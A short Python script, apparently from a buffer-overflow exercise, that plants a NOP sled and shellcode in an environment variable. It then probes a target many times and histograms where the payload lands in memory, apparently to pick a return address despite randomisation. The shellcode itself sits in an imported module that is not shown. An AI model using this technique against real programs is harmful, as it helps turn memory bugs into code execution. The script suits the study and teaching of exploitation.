#!/usr/bin/env python3
import statistics, sys, common
mode = sys.argv[1] if len(sys.argv) > 1 else "argv"
n = int(sys.argv[2]) if len(sys.argv) > 2 else 1000
env = {} if mode == "argv" else {"EGG": b"\x90" * common.ENV_SLED_LEN + common.SHELLCODE}
arg = b"A" * common.PAYLOAD_LEN  # même longueur que le payload final

addrs = sorted(common.probe(arg, env=env)[1 if mode == "env" else 0] for _ in range(n))
median = statistics.median(addrs)
print(f"[{mode}] n={n} min={min(addrs):#x} max={max(addrs):#x} median={int(median):#x}")
print(f"spread = {(max(addrs) - min(addrs)) / 1024 / 1024:.2f} MiB, distinct = {len(set(addrs))}")
width = (max(addrs) - min(addrs)) // 16 + 1
for i in range(16):
    lo = min(addrs) + i * width
    cnt = sum(lo <= a < lo + width for a in addrs); print(f"{lo:#x} {'#' * (cnt // 5)} {cnt}")
open(f"samples_{mode}.txt", "w").write("".join(f"{a:#x}\n" for a in addrs))
